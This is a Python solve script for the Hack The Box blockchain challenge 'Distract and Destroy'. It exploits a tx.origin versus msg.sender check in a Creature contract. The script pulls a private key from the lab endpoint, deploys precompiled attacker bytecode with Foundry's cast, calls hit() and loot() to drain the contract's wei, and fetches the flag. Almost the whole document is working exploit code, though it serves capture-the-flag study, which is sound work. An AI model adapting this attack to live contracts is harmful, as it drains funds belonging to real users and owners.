#!/usr/bin/env python3
"""Distract and Destroy (HTB blockchain) - tx.origin vs msg.sender in Creature.attack.

Creature.attack only deals damage when tx.origin != msg.sender and the caller
is not aggro. The first caller becomes aggro. So:
  1. attack(0) from the EOA sets aggro to the player (no damage, tx.origin == msg.sender).
  2. Deploy Attacker and call hit(): msg.sender is the contract, tx.origin is the
     player, and aggro is the player, so attack(1000) deals 1000 damage.
  3. loot() from the EOA drains the 10 wei left in Creature and sets isSolved().

Needs Foundry's cast on PATH. The flag comes from /flag once isSolved() is true.

Usage:
    python3 solve.py <target_ip> <target_port>
"""
import json
import subprocess
import sys
import urllib.request

ATTACKER_BYTECODE = "0x60a060405234801561000f575f5ffd5b50604051610354380380610354833981810160405281019061003191906100da565b8073ffffffffffffffffffffffffffffffffffffffff1660808173ffffffffffffffffffffffffffffffffffffffff168152505050610105565b5f5ffd5b5f73ffffffffffffffffffffffffffffffffffffffff82169050919050565b5f6100988261006f565b9050919050565b5f6100a98261008e565b9050919050565b6100b98161009f565b81146100c3575f5ffd5b50565b5f815190506100d4816100b0565b92915050565b5f602082840312156100ef576100ee61006b565b5b5f6100fc848285016100c6565b91505092915050565b6080516102326101225f395f81816062015260ec01526102325ff3fe608060405234801561000f575f5ffd5b5060043610610034575f3560e01c80632ae3594a14610038578063cc1f2afa14610042575b5f5ffd5b610040610060565b005b61004a6100ea565b6040516100579190610188565b60405180910390f35b7f000000000000000000000000000000000000000000000000000000000000000073ffffffffffffffffffffffffffffffffffffffff166364dd891a6103e86040518263ffffffff1660e01b81526004016100bb91906101e3565b5f604051808303815f87803b1580156100d2575f5ffd5b505af11580156100e4573d5f5f3e3d5ffd5b50505050565b7f000000000000000000000000000000000000000000000000000000000000000081565b5f73ffffffffffffffffffffffffffffffffffffffff82169050919050565b5f819050919050565b5f61015061014b6101468461010e565b61012d565b61010e565b9050919050565b5f61016182610136565b9050919050565b5f61017282610157565b9050919050565b61018281610168565b82525050565b5f60208201905061019b5f830184610179565b92915050565b5f819050919050565b5f819050919050565b5f6101cd6101c86101c3846101a1565b61012d565b6101aa565b9050919050565b6101dd816101b3565b82525050565b5f6020820190506101f65f8301846101d4565b9291505056fea2646970667358221220ba5ebc994a94ef8afda0bbf89b0c63f5d618de5d4cd6a5080c42a31b2fb6548c64736f6c63430008260033"


def cast(*args):
    out = subprocess.run(["cast", *args], capture_output=True, text=True, check=True)
    return out.stdout.strip()


def main():
    if len(sys.argv) != 3:
        print(__doc__)
        sys.exit(1)

    ip, port = sys.argv[1], sys.argv[2]
    base = f"http://{ip}:{port}"
    rpc = f"{base}/rpc"

    info = json.load(urllib.request.urlopen(f"{base}/connection_info", timeout=10))
    pk = info["PrivateKey"]
    target = info["TargetAddress"]
    setup = info["setupAddress"]

    cast("send", target, "attack(uint256)", "0", "--rpc-url", rpc, "--private-key", pk)

    # Constructor argument (address) is appended to the creation bytecode, left-padded to 32 bytes.
    ctor_arg = target[2:].lower().rjust(64, "0")
    attacker = cast("send", "--rpc-url", rpc, "--private-key", pk, "--json",
                    "--create", ATTACKER_BYTECODE + ctor_arg)
    attacker_addr = json.loads(attacker)["contractAddress"]

    cast("send", attacker_addr, "hit()", "--rpc-url", rpc, "--private-key", pk)
    cast("send", target, "loot()", "--rpc-url", rpc, "--private-key", pk)

    solved = cast("call", setup, "isSolved()(bool)", "--rpc-url", rpc)
    print(f"isSolved: {solved}")
    if solved == "true":
        print(urllib.request.urlopen(f"{base}/flag", timeout=10).read().decode())


if __name__ == "__main__":
    main()
